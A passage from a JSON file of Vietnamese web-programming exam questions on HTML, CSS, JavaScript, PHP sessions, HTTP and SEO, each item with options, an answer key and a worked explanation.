   "why": "`<meta name=\"description\" content=\"...\">` là đoạn tóm tắt ngắn. Google thường hiện nó **bên dưới** tiêu đề và URL. Danh sách từ khóa thuộc `meta keywords`.",
   "lo": "L.O.1.3",
   "exam": 30,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 31",
   "q": "Trong PHP sử dụng thư viện mysqli, phát biểu nào có thể được dùng để chọn cơ sở dữ liệu có tên là dbname",
   "options": [
    "`mysqli->select_db('dbname');`",
    "`$mysqli->select_db('dbname');`",
    "`mysqli-select_db('dbname');`",
    "`$mysqli-select_db('dbname');`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 31 (đề không kèm đáp án, trang tự giải)",
   "why": "Biến PHP có `$`, gọi phương thức của object bằng `->`. Dạng thủ tục tương đương: `mysqli_select_db($conn, 'dbname')`.",
   "lo": "L.O.3.3",
   "exam": 31,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 32",
   "q": "Trong ngôn ngữ PHP, chúng ta sử dụng hàm nào sau đây để bắt đầu một session?",
   "options": [
    "`session_start()`",
    "`session_begin()`",
    "`begin_session()`",
    "`start_session()`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 32 (đề không kèm đáp án, trang tự giải)",
   "why": "Các hàm session đều bắt đầu bằng `session_`: `session_start`, `session_unset`, `session_destroy`, `session_id`, `session_regenerate_id`.",
   "lo": "L.O.2.2",
   "exam": 32,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 33",
   "q": "Chọn phát biểu đúng trong các phát biểu dưới đây về AJAX?",
   "options": [
    "AJAX là một ngôn ngữ lập trình",
    "Đối tượng XMLHttpRequest có thể được vô hiệu hoá (disabled) trong cửa sổ cấu hình của trình duyệt web",
    "Đối tượng XMLHttpRequest hỗ trợ phương thức có tên là \"quit\"",
    "Tất cả các phát biểu trên đều sai"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 33 (đề không kèm đáp án, trang tự giải)",
   "why": "AJAX là kỹ thuật, không phải ngôn ngữ. Trình duyệt chỉ cho tắt JavaScript, không có mục riêng để tắt XMLHttpRequest. Phương thức hủy là `abort()`.",
   "lo": "L.O.1.2",
   "exam": 33,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 34",
   "q": "Thuộc tính CSS nào sau đây được dùng để tạo hiệu ứng chữ in nghiêng (italic)?",
   "options": [
    "`font-style`",
    "`font-weight`",
    "`font-variant`",
    "`font-family`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 34 (đề không kèm đáp án, trang tự giải)",
   "why": "`font-style: italic` là nghiêng, `font-weight: bold` là đậm, `text-decoration: underline` là gạch chân.",
   "lo": "L.O.1.2",
   "exam": 34,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 35",
   "q": "Loại tấn công nào trong đó kẻ tấn công chèn mã độc javascript vào các trang web để thực thi trên máy nạn nhân?",
   "options": [
    "Cross-Site Scripting",
    "Path traversal attack",
    "Buffer overflows",
    "Command injection"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 35 (đề không kèm đáp án, trang tự giải)",
   "why": "Từ khóa nhận ra: **JavaScript** + **trình duyệt nạn nhân** = XSS. Command injection chạy lệnh hệ điều hành trên **server**; path traversal đọc tệp bằng `../`.",
   "lo": "L.O.4.3",
   "exam": 35,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 36",
   "q": "Đoạn mã javascript bên dưới lần lượt in ra những số nào trong console?\n```js\nvar a = 0;\nvar b = 0;\nwhile (a < 3)\n{\n  a++;\n  b += a;\n  console.log(b);\n}\n```",
   "options": [
    "136",
    "01",
    "013",
    "123"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 36 (đề không kèm đáp án, trang tự giải)",
   "why": "1. a = 1, b = 0 + 1 = **1**\n2. a = 2, b = 1 + 2 = **3**\n3. a = 3, b = 3 + 3 = **6**, dừng vì a < 3 sai.",
   "lo": "L.O.1.2",
   "exam": 36,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 37",
   "q": "Loại phương thức nào của HTML Form nối dữ liệu người dùng vào địa chỉ của trang web, tách biệt bằng dấu chấm hỏi (?)",
   "options": [
    "PUT",
    "GET",
    "POST",
    "GET và PUT"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 37 (đề không kèm đáp án, trang tự giải)",
   "why": "GET đưa dữ liệu lên URL nên bookmark và chia sẻ được, nhưng không dùng cho mật khẩu. HTML form chỉ hỗ trợ `get` và `post`, không có `put`.",
   "lo": "L.O.2.2",
   "exam": 37,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 38",
   "q": "Trong ngôn ngữ lập trình javascript, tên biến nào sau đây là không hợp lệ?",
   "options": [
    "`var21`",
    "`_temp`",
    "`VAR21`",
    "`21var`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 38 (đề không kèm đáp án, trang tự giải)",
   "why": "Tên biến bắt đầu bằng chữ cái, `_` hoặc `$`, **không bắt đầu bằng số**. `VAR21` hợp lệ vì JS phân biệt hoa thường và chỉ `var` là từ khóa.",
   "lo": "L.O.1.2",
   "exam": 38,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 39",
   "q": "Mã trạng thái phản hồi HTTP 301 có tác dụng?",
   "options": [
    "Thông báo rằng các trang web hoặc URL đã chuyển hướng tạm thời sang một địa chỉ mới",
    "Thông báo tài nguyên yêu cầu truy cập chỉ có thể truy cập được khi có sử dụng proxy",
    "Thông báo rằng các trang web hoặc URL đã chuyển hướng vĩnh viễn sang một địa chỉ mới",
    "Thông báo cho biết không cần truyền lại các tài nguyên được yêu cầu"
   ],
   "key": [
    2
   ],
   "source": "Đề HK202, câu 39 (đề không kèm đáp án, trang tự giải)",
   "why": "• **301** vĩnh viễn (tốt cho SEO)\n• **302** tạm thời\n• **304** không đổi, dùng lại bản cache\n• **305** phải dùng proxy",
   "lo": "L.O.1.1",
   "exam": 39,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 40",
   "q": "Phát biểu jQuery nào thay đổi màu nền của tất cả phần tử `span` trong trang web thành màu xanh (blue)?",
   "options": [
    "`$(\"span\").css(\"background-color\",\"blue\");`",
    "`$(\"span\").manipulate(\"background-color\",\"blue\");`",
    "`$(\"span\").layout(\"background-color\",\"blue\");`",
    "`$(\"span\").style(\"background-color\",\"blue\");`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 40 (đề không kèm đáp án, trang tự giải)",
   "why": "`.css(tên, giá trị)` đặt thuộc tính CSS. `.attr()` đặt thuộc tính **HTML** (như `href`, `src`). jQuery không có `.style()` hay `.layout()`.",
   "lo": "L.O.1.2",
   "exam": 40,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 41",
   "q": "Bộ chọn CSS nào đúng để chọn các phần tử có tên thẻ là div và có thuộc tính attr có giá trị kết thúc bằng chuỗi value?",
   "options": [
    "`div[attr$=value]`",
    "`div[attr^=value]`",
    "`div > [attr*=value]`",
    "`div[attr*=value]`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 41 (đề không kèm đáp án, trang tự giải)",
   "why": "• `^=` bắt đầu bằng\n• `$=` kết thúc bằng\n• `*=` có chứa\n**Mẹo nhớ:** giống biểu thức chính quy, `^` là đầu, `$` là cuối.",
   "lo": "L.O.1.2",
   "exam": 41,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 42",
   "q": "Ngôn ngữ javascript có thể được sử dụng trong trường hợp nào dưới đây?",
   "options": [
    "Thay đổi hình ảnh hiển thị trên trang web",
    "Kiểm tra dữ liệu đầu vào",
    "Tạo hiệu ứng chữ di chuyển trên màn hình",
    "Tất cả đều đúng"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 42 (đề không kèm đáp án, trang tự giải)",
   "why": "Cả ba đều là việc JS làm được ở trình duyệt. So với HK211 câu 51: ở đó có thêm \"đọc session\" và \"kết nối MySQL\" nên không chọn \"tất cả\" được.",
   "lo": "L.O.1.2",
   "exam": 42,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 43",
   "q": "Đoạn mã PHP dưới đây sẽ xuất ra kết quả gì khi được thực thi?\n```php\n$x = 5;\necho $x;\necho \" \";\necho $x+++$x++.$x---$x--;\n```",
   "options": [
    "5 121",
    "5 131",
    "5 101",
    "5 111"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 43 (đề không kèm đáp án, trang tự giải)",
   "why": "Tách biểu thức: `($x++ + $x++) . ($x-- - $x--)`\n1. `echo $x` in **5**, rồi một dấu cách.\n2. `$x++` trả 5 (x = 6), `$x++` trả 6 (x = 7). Tổng **11**.\n3. `$x--` trả 7 (x = 6), `$x--` trả 6 (x = 5). Hiệu **1**.\n4. Nối chuỗi: `11` và `1` → **111**.\nKết quả: **5 111**.",
   "lo": "L.O.2.1",
   "exam": 43,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 44",
   "q": "Phương thức nào sau đây không phải là một phương thức hợp lệ trong giao thức HTTP?",
   "options": [
    "POST",
    "CREATE",
    "OPTION",
    "PUT"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 44 (đề không kèm đáp án, trang tự giải)",
   "why": "Các phương thức HTTP: GET, POST, PUT, PATCH, DELETE, HEAD, **OPTIONS**. Không có CREATE; tạo mới tài nguyên dùng POST.\n**Lưu ý:** đề in \"OPTION\" thiếu chữ S. LMS chấm CREATE.",
   "lo": "L.O.1.1",
   "exam": 44,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 45",
   "q": "Sơ đồ trang web (sitemap) là một tập tin chứa dữ liệu theo định dạng nào sau đây?",
   "options": [
    "xml",
    "rss",
    "json",
    "txt"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 45 (đề không kèm đáp án, trang tự giải)",
   "why": "Dạng chuẩn là `sitemap.xml`, liệt kê URL kèm `<lastmod>`, `<changefreq>`, `<priority>`. Còn `robots.txt` mới là tệp txt.",
   "lo": "L.O.1.3",
   "exam": 45,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 46",
   "q": "Trong javascript, hàm nào sau đây có thể dùng để kiểm tra một giá trị có phải là kiểu số hay không?",
   "options": [
    "`nonNaN()`",
    "`NaN()`",
    "`isNonNaN()`",
    "`isNaN()`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK202, câu 46 (đề không kèm đáp án, trang tự giải)",
   "why": "`isNaN(x)` trả về `true` khi x **không phải** số (Not a Number). Ví dụ `isNaN(\"abc\")` là `true`, `isNaN(\"12\")` là `false`.\n**Tránh nhầm:** `isNaN(\"\")` là `false` vì chuỗi rỗng đổi thành 0. Khi kiểm tra ô nhập, phải kiểm tra rỗng riêng.",
   "lo": "L.O.1.2",
   "exam": 46,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 47",
   "q": "Thuộc tính trong các phần tử HTML5 dùng để định nghĩa CSS inline là?",
   "options": [
    "`define`",
    "`style`",
    "`link`",
    "`type`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 47 (đề không kèm đáp án, trang tự giải)",
   "why": "Ví dụ `<p style=\"color:red\">`. Phân biệt: **thuộc tính** `style` là inline, **thẻ** `<style>` là internal, thẻ `<link>` là external.",
   "lo": "L.O.1.2",
   "exam": 47,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 48",
   "q": "Kết quả trong console là gì?\n```js\nvar intArr = [1, 2, 3]\nconsole.log(typeof intArr)\n```",
   "options": [
    "object",
    "NaN",
    "array",
    "int"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 48 (đề không kèm đáp án, trang tự giải)",
   "why": "Mảng trong JS là một loại **object**, nên `typeof []` là `\"object\"`. Muốn kiểm tra mảng thì dùng `Array.isArray(intArr)`.",
   "lo": "L.O.1.2",
   "exam": 48,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 49",
   "q": "Trong SEO, SERP là viết tắt của?",
   "options": [
    "Search Engine Result Page",
    "Standard Enlisting Rank Protocol",
    "Search Engine Rating Procedure",
    "Search Entry Rating Procedure"
   ],
   "key": [
    0
   ],
   "source": "Đề HK202, câu 49 (đề không kèm đáp án, trang tự giải)",
   "why": "SERP là **trang kết quả** hiện ra sau khi tìm kiếm. Mục tiêu của SEO là có thứ hạng cao trên SERP ở phần kết quả tự nhiên (organic).",
   "lo": "L.O.1.3",
   "exam": 49,
   "ex": "hk202"
  },
  {
   "section": "HK202 · Câu 50",
   "q": "Cho liên kết sau. Phát biểu nào đúng khi người dùng nhấn chuột vào?\n```html\n<a href=\"index.html\" target=\"_blank\" id=\"target\">Liên kết</a>\n```",
   "options": [
    "Tài liệu liên kết được mở ra trong cửa sổ cha",
    "Tài liệu liên kết được mở ra trong một tab mới",
    "Tài liệu liên kết được mở ra trong tab hiện tại",
    "Tài liệu liên kết được mở ra trong phần tử iframe có id là target"
   ],
   "key": [
    1
   ],
   "source": "Đề HK202, câu 50 (đề không kèm đáp án, trang tự giải)",
   "why": "Nơi mở liên kết do thuộc tính `target` quyết định: `_blank` là tab mới, `_self` là tab hiện tại (mặc định), `_parent` là khung cha, `_top` là toàn cửa sổ.\n**Tránh nhầm:** `id=\"target\"` chỉ là tên định danh của chính thẻ `<a>`, đặt để gài bẫy.",
   "lo": "L.O.1.2",
   "exam": 50,
   "ex": "hk202"
  },
  {
   "section": "HK222 · Câu 1",
   "q": "Trang có CSS sau. Màu nền ở màn hình rộng 600px và 1200px lần lượt là gì?\n```css\nbody { background-color: white; }\n@media screen and (max-width: 768px) {\n  body { background-color: red; }\n}\n```",
   "options": [
    "Trắng, đỏ",
    "Đỏ, trắng",
    "Đỏ, đỏ",
    "Trắng, trắng"
   ],
   "key": [
    1
   ],
   "source": "Đề HK222, câu 1",
   "why": "1. 600 ≤ 768: khớp `@media`, viết sau nên đè lên → **đỏ**.\n2. 1200 > 768: không khớp → **trắng**.\nĐề gốc yêu cầu tự viết CSS này, bài viết mã nằm ở mục Tự luận.",
   "lo": "L.O.1.2",
   "exam": 1,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 2",
   "q": "Người dùng click vào chữ \"Three\". Console in ra gì?\n```html\n<div id=\"one\">One\n  <div id=\"two\">Two\n    <div id=\"three\">Three\n      <div id=\"four\">Four</div>\n    </div>\n  </div>\n</div>\n<script>\nconst divs = document.getElementsByTagName('div');\nfor (let i = 0; i < divs.length; i++) {\n  divs[i].addEventListener(\"click\", (e) =>\n    console.log(e.currentTarget.id, e.currentTarget == e.target));\n}\n</script>\n```",
   "options": [
    "`three true`, `two false`, `one false`",
    "`one false`, `two false`, `three true`",
    "`three true`",
    "`four false`, `three true`, `two false`, `one false`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK222, câu 2",
   "why": "Sự kiện **nổi bọt (bubbling)** từ phần tử được bấm lên cha: three → two → one. Phần tử four nằm **bên trong** three nên không nhận được.\n• `e.target`: phần tử bị bấm, luôn là three.\n• `e.currentTarget`: phần tử đang chạy hàm xử lý.\nVì vậy chỉ dòng đầu là `true`. Đề gốc còn in thêm nội dung chữ: `ThreeFour`, `TwoThreeFour`, `OneTwoThreeFour`.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 3",
   "q": "Kết quả của biểu thức sau là gì?\n```js\n\"Khoa KH&KT May Tinh\".match(/[^ht\\siT]/g)\n```",
   "options": [
    "`['K','o','a','K','H','&','K','M','a','y','n']`",
    "`['h','T','T','i','h']`",
    "`['K','h','o','a','K','H','K','T']`",
    "`null`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK222, câu 3",
   "why": "Dấu `^` **đầu ngoặc vuông** nghĩa là \"không phải\". Mẫu lấy mọi ký tự khác `h`, `t`, khoảng trắng (`\\s`), `i`, `T`. Cờ `g` lấy tất cả.\nDuyệt: K ~~h~~ o a · K H & K ~~T~~ · M a y · ~~T i~~ n ~~h~~.\nChữ **H hoa** được giữ vì mẫu chỉ loại `h` thường.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$i = 0x56;\n$j = 92;\n$k = 0x23;\necho ((+ +$i + $j) > !($j - $k));\n```",
   "options": [
    "1",
    "0",
    "178",
    "Báo lỗi cú pháp"
   ],
   "key": [
    0
   ],
   "source": "Đề HK222, câu 5",
   "why": "1. `0x56` = 86, `0x23` = 35.\n2. Vế trái: 86 + 92 = 178.\n3. Vế phải: `!(92 − 35)` = `!57` = `false`.\n4. `178 > false`: so sánh với boolean thì 178 thành `true`; `true > false` là đúng.\n`echo true` in ra **1**.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 5",
   "q": "Kết quả in ra là gì (bỏ qua warning)?\n```php\n$a = 0x386;\n$b = 2;\n$c = ++$a + $b;\necho \"HCMUT_$c0047\";\n```",
   "options": [
    "`HCMUT_9050047`",
    "`HCMUT_`",
    "`HCMUT_$c0047`",
    "`HCMUT_905`"
   ],
   "key": [
    1
   ],
   "source": "Đề HK222, câu 5",
   "why": "Trong nháy kép, PHP lấy tên biến **dài nhất có thể**: `$c0047`, không phải `$c`. Biến này không tồn tại nên thành chuỗi rỗng, kèm warning.\nMuốn in đúng phải viết `\"HCMUT_{$c}0047\"`.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 5",
   "q": "Kết quả là gì?\n```php\nfunction check($num) {\n    if ($num == 4) echo \"HCMUT\";\n    else if ($num == 8) echo \"KH&KT May Tinh\";\n    else if ($num == 12) echo \"HT&M May Tinh\";\n    else echo \"Bach Khoa\";\n}\n$can = strpos(\"Khoa KH&KT May Tinh\", \"kt\");\ncheck($can);\n```",
   "options": [
    "HCMUT",
    "KH&KT May Tinh",
    "HT&M May Tinh",
    "Bach Khoa"
   ],
   "key": [
    3
   ],
   "source": "Đề HK222, câu 5",
   "why": "`strpos` **phân biệt hoa thường**. Chuỗi có \"KT\" hoa, không có \"kt\" thường, nên trả về `false`. `false` không bằng 4, 8, 12, vào nhánh cuối: **Bach Khoa**.\nDùng `stripos` (có chữ **i**) thì mới không phân biệt hoa thường, và trả về 8.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk222"
  },
  {
   "section": "HK222 · Câu 5",
   "q": "Đoạn mã chạy lần đầu với session rỗng. Bảng đáp án kèm đề ghi kết quả nào?\n```php\nsession_start();\narray_unshift($_SESSION, \"admin\");\nsession_destroy();\nsession_unset();\necho $_SESSION[0];\n```",
   "options": [
    "admin",
    "Không in gì",
    "0",
    "Array"
   ],
   "key": [
    0
   ],
   "source": "Đề HK222, câu 5",
   "why": "`array_unshift` chèn \"admin\" vào đầu mảng nên `$_SESSION[0]` = \"admin\". `session_destroy()` không xóa mảng. Sau khi phiên đã hủy, `session_unset()` không còn phiên để xóa (trả về `false`), nên giá trị vẫn còn: **admin**.\nĐã chạy thử trên PHP 8.4, kết quả giống bảng đáp án.\n**Mẹo:** thứ tự đúng khi đăng xuất là `session_unset()` **trước**, `session_destroy()` **sau**.",
   "lo": "L.O.2.2",
   "exam": 5,
   "ex": "hk222"
  },
  {
   "section": "HK221 · Câu 1",
   "q": "Tài liệu HTML5 sau có 4 lỗi. Phương án nào **không** phải là lỗi?\n```html\n<!DOCTYPE html>\n<html>\n<header>\n  <title>Trường Đại Học Bách Khoa</title>\n  <meta charset=\"UTF-8\">\n  <style type=\"text/css\">\n    a:link { color: blue }\n    .wrapper { bg-color: yellow; }\n  </style>\n</header>\n<body>\n  <div class=\"wrapper\">\n    <h1>Khoa KH&amp;KT Máy Tính</h1>\n    <p><a href=\"//cse.hcmut.edu.vn\" target=\"blank\">Trang chủ</a>\n  </div>\n  </p>\n</body>\n</html>\n```",
   "options": [
    "Dùng `<header>` thay cho `<head>`",
    "Thuộc tính `bg-color`",
    "`target=\"blank\"` thiếu dấu gạch dưới",
    "`href=\"//cse.hcmut.edu.vn\"` không có `https:`"
   ],
   "key": [
    3
   ],
   "source": "Đề HK221, câu 1",
   "why": "4 lỗi theo đáp án:\n1. `<header>` phải là `<head>`.\n2. `bg-color` phải là `background-color`.\n3. `<p>` và `<div>` đóng chéo nhau.\n4. `target=\"blank\"` phải là `_blank`.\n`//tên-miền` là URL hợp lệ, dùng cùng giao thức với trang hiện tại.",
   "lo": "L.O.4.2",
   "exam": 1,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 2",
   "q": "Dòng chữ \"Môn học Lập trình web\" có màu gì?\n```html\n<style>\n  .text span { color: red !important }\n  span { color: blue }\n  h1 > div * { color: green !important }\n  h1 span { color: yellow }\n  p .span { color: black !important }\n  span.text { color: red }\n  h1 > div > span { color: orange }\n</style>\n<h1><div><p style=\"color: red\">\n  <span class=\"text\">Môn học Lập trình web</span>\n</p></div></h1>\n```",
   "options": [
    "Đỏ",
    "Xanh lá cây",
    "Đen",
    "Vàng"
   ],
   "key": [
    1
   ],
   "source": "Đề HK221, câu 2",
   "why": "Trước tiên lọc quy tắc `!important`:\n1. `.text span`: span không nằm trong .text → không khớp.\n2. `p .span`: tìm **class** tên span → không khớp.\n3. `h1 > div *`: mọi phần tử trong div, là con của h1 → **khớp**.\nChỉ còn một quy tắc `!important` nên chữ **xanh lá**. `style=\"color:red\"` nằm trên `<p>`, span chỉ kế thừa, mà kế thừa thì thua quy tắc chọn trực tiếp.",
   "lo": "L.O.1.2",
   "exam": 2,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 3",
   "q": "Console in ra gì?\n```js\nvar course = '0LTWeb';\nvar year = 2019;\nconsole.log(course + year);\nconsole.log(parseInt(course) + year);\n```",
   "options": [
    "`0LTWeb2019` và `2019`",
    "`0LTWeb2019` và `NaN`",
    "`2019` và `2019`",
    "`0LTWeb2019` và `02019`"
   ],
   "key": [
    0
   ],
   "source": "Đề HK221, câu 3",
   "why": "1. Chuỗi + số = **nối chuỗi**.\n2. `parseInt('0LTWeb')` đọc số từ đầu chuỗi đến ký tự đầu tiên không phải số: được **0**. 0 + 2019 = 2019.\nNếu chuỗi bắt đầu bằng chữ, `parseInt` trả về `NaN`.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 3",
   "q": "Console in ra gì?\n```js\nvar arr = [1,2,,3,4,,];\narr[20] = 5;\nconsole.log(arr.length);\n```",
   "options": [
    "7",
    "6",
    "21",
    "5"
   ],
   "key": [
    2
   ],
   "source": "Đề HK221, câu 3",
   "why": "Gán ở chỉ số 20 nên độ dài thành 20 + 1 = **21**. Trước khi gán, mảng dài 6 (dấu phẩy cuối cùng bị bỏ qua).",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 3",
   "q": "Console lần lượt in ra gì?\n```js\nvar a = 1;\nvar b = 0;\nwhile (a <= 3) {\n  a++;\n  b += a * 2;\n  console.log(b);\n}\n```",
   "options": [
    "2 6 12",
    "4 10 18",
    "4 6 8",
    "4 10"
   ],
   "key": [
    1
   ],
   "source": "Đề HK221, câu 3",
   "why": "`a++` chạy **trước** khi cộng:\n1. a = 2: b = 0 + 4 = **4**\n2. a = 3: b = 4 + 6 = **10**\n3. a = 4: b = 10 + 8 = **18**, rồi 4 ≤ 3 sai nên dừng.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 3",
   "q": "Console in ra gì?\n```js\nlet c = { name: 'BK' };\nlet d;\nd = c;\nc.name = 'BKHCM';\nconsole.log(d.name);\n```",
   "options": [
    "BK",
    "BKHCM",
    "undefined",
    "null"
   ],
   "key": [
    1
   ],
   "source": "Đề HK221, câu 3",
   "why": "`d = c` chỉ sao chép **tham chiếu**, cả hai trỏ tới cùng một object. Sửa qua `c` thì đọc qua `d` cũng thấy. Muốn tạo bản sao: `d = { ...c }`.",
   "lo": "L.O.1.2",
   "exam": 3,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 5",
   "q": "Kết quả là gì?\n```php\nfunction show($num) {\n    if ($num == 22)\n        echo \"KH&KT\";\n    if ($num == 28)\n        echo \"May Tinh\";\n    else\n        echo \"TP.HCM\";\n}\n$can = stripos(\"Khoa KH&KT MT, Truong DHBK TP.HCM\", \"DHBK\");\nshow($can);\n```",
   "options": [
    "KH&KT",
    "TP.HCM",
    "KH&KTTP.HCM",
    "May Tinh"
   ],
   "key": [
    2
   ],
   "source": "Đề HK221, câu 5",
   "why": "1. \"DHBK\" bắt đầu ở vị trí **22** (đếm từ 0).\n2. `if` thứ nhất đúng: in `KH&KT`.\n3. `if` thứ hai **độc lập**, 22 khác 28 nên chạy `else`: in `TP.HCM`.\n**Tránh nhầm:** `else` chỉ thuộc về `if` gần nhất. Nếu dòng hai là `else if` thì kết quả chỉ là `KH&KT`.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$a = 15;\n$b = 20;\nif ($a < ++$a || $b < ++$b) {\n    echo \"True\";\n} else {\n    echo \"False\";\n}\n```",
   "options": [
    "True",
    "False",
    "1",
    "Lỗi"
   ],
   "key": [
    1
   ],
   "source": "Đề HK221, câu 5",
   "why": "PHP tăng biến trước rồi mới đọc `$a` ở vế trái, nên thành `16 < 16`, sai. Tương tự `21 < 21`, sai. Kết quả **False**, khớp bảng đáp án và khớp khi chạy thử PHP 8.4.\n**Lưu ý:** cùng biểu thức này ở JavaScript cho `15 < 16`, đúng. Khi viết mã thật, đừng vừa đọc vừa tăng một biến trong cùng biểu thức.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 5",
   "q": "Người dùng vào trang lần đầu. Kết quả là gì?\n```php\nsession_start();\nif (!isset($_SESSION['user'])) {\n    $_SESSION['user'] = \"temp\";\n    session_destroy();\n}\necho json_encode($_SESSION);\n```",
   "options": [
    "`[]`",
    "`null`",
    "`{\"user\":\"temp\"}`",
    "`temp`"
   ],
   "key": [
    2
   ],
   "source": "Đề HK221, câu 5",
   "why": "`session_destroy()` xóa dữ liệu trên server nhưng **không xóa mảng `$_SESSION`** trong lần chạy này. `json_encode` đổi mảng kết hợp thành object JSON: `{\"user\":\"temp\"}`.",
   "lo": "L.O.2.2",
   "exam": 5,
   "ex": "hk221"
  },
  {
   "section": "HK221 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$x = 5;\n$y = 10;\nfunction fun() {\n    $y = $GLOBALS['x'] + $GLOBALS['y'];\n}\nfun();\necho \"$y\";\n```",
   "options": [
    "15",
    "10",
    "5",
    "Lỗi"
   ],
   "key": [
    1
   ],
   "source": "Đề HK221, câu 5",
   "why": "`$y` bên trong hàm là biến **cục bộ**, được gán 15 rồi mất khi hàm kết thúc. `$y` bên ngoài vẫn là **10**. Muốn đổi biến ngoài phải viết `$GLOBALS['y'] = ...` hoặc `global $y;`.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk221"
  },
  {
   "section": "HK212 · Câu 1",
   "q": "Tài liệu HTML5 sau có 4 lỗi. Phương án nào **không** phải là lỗi?\n```html\n<!DOCTYPE html>\n<html>\n<title>Trường Đại Học Bách Khoa</title>\n<head>\n  <meta charset=\"UTF-8\">\n  <style type=\"text/css\">\n    a:link { color: blue }\n    .wrapper { bgcolor: yellow; }\n  </style>\n</head>\n<body>\n  <div class=\"wrapper\">\n    <h1>Khoa KH&amp;KT Máy Tính</h1>\n    <p><a href=\"https://cse.hcmut.edu.vn\" target=\"blank\">Trang chủ</a>\n  </div>\n  </p>\n</body>\n</html>\n```",
   "options": [
    "`<title>` đặt ngoài `<head>`",
    "`bgcolor` trong CSS",
    "`KH&amp;KT` trong `<h1>`",
    "`<p>` và `<div>` đóng chéo nhau"
   ],
   "key": [
    2
   ],
   "source": "Đề HK212, câu 1",
   "why": "4 lỗi: `<title>` phải nằm trong `<head>`; `bgcolor` phải là `background-color`; `<p>` và `<div>` đóng chéo; `target=\"blank\"` phải là `_blank`.\n`&amp;` là cách viết **đúng** của ký tự `&` trong HTML.",
   "lo": "L.O.4.2",
   "exam": 1,
   "ex": "hk212"
  },
  {
   "section": "HK212 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$arr1 = [\"Bk\" => \"1\", \"hcm\" => \"2\"];\n$arr2 = [\"HCM\" => \"3\", \"Bk\" => \"4\", \"MT\" => 5];\necho count($arr1 + $arr2);\n```",
   "options": [
    "5",
    "4",
    "3",
    "2"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212, câu 5",
   "why": "`+` với mảng là phép **hợp theo khóa**: khóa trùng thì giữ giá trị của mảng **bên trái**. Khóa phân biệt hoa thường, nên `hcm` khác `HCM`.\nKết quả có 4 khóa: Bk (giá trị \"1\"), hcm, HCM, MT.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk212"
  },
  {
   "section": "HK212 · Câu 5",
   "q": "Kết quả là gì?\n```php\n$a = \"0\";\n$c = $b = empty($a);\n$d = ++$b + $a;\necho $d;\n```",
   "options": [
    "0",
    "1",
    "2",
    "true"
   ],
   "key": [
    1
   ],
   "source": "Đề HK212, câu 5",
   "why": "1. `empty(\"0\")` là `true` (bẫy: chuỗi \"0\" được coi là rỗng). Vậy `$b = true`.\n2. `++` **không có tác dụng** với boolean, `$b` vẫn là `true`.\n3. `true + \"0\"` = 1 + 0 = **1**.",
   "lo": "L.O.2.1",
   "exam": 5,
   "ex": "hk212"
  },
  {
   "section": "HK212 · Câu 5",
